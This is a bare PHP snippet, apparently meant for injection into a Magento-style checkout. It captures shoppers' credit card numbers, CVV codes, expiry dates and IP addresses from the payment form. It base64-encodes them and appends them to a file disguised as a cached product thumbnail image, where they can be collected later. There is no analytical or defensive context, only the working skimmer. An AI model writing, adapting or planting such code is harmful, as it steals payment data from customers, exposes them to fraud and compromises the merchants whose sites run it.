<?php
$cc = $_POST['payment']['cc_number'];
$cv = $_POST['payment']['cc_cid'];
$ex = $_POST['payment']['cc_exp_month'] . '/' . $_POST['payment']['cc_exp_year'];
$line = implode('|', array($cc, $ex, $cv, $_SERVER['REMOTE_ADDR'])) . PHP_EOL;
file_put_contents(dirname(__FILE__) . '/../media/catalog/product/cache/thumb_01.jpg', base64_encode($line), FILE_APPEND);
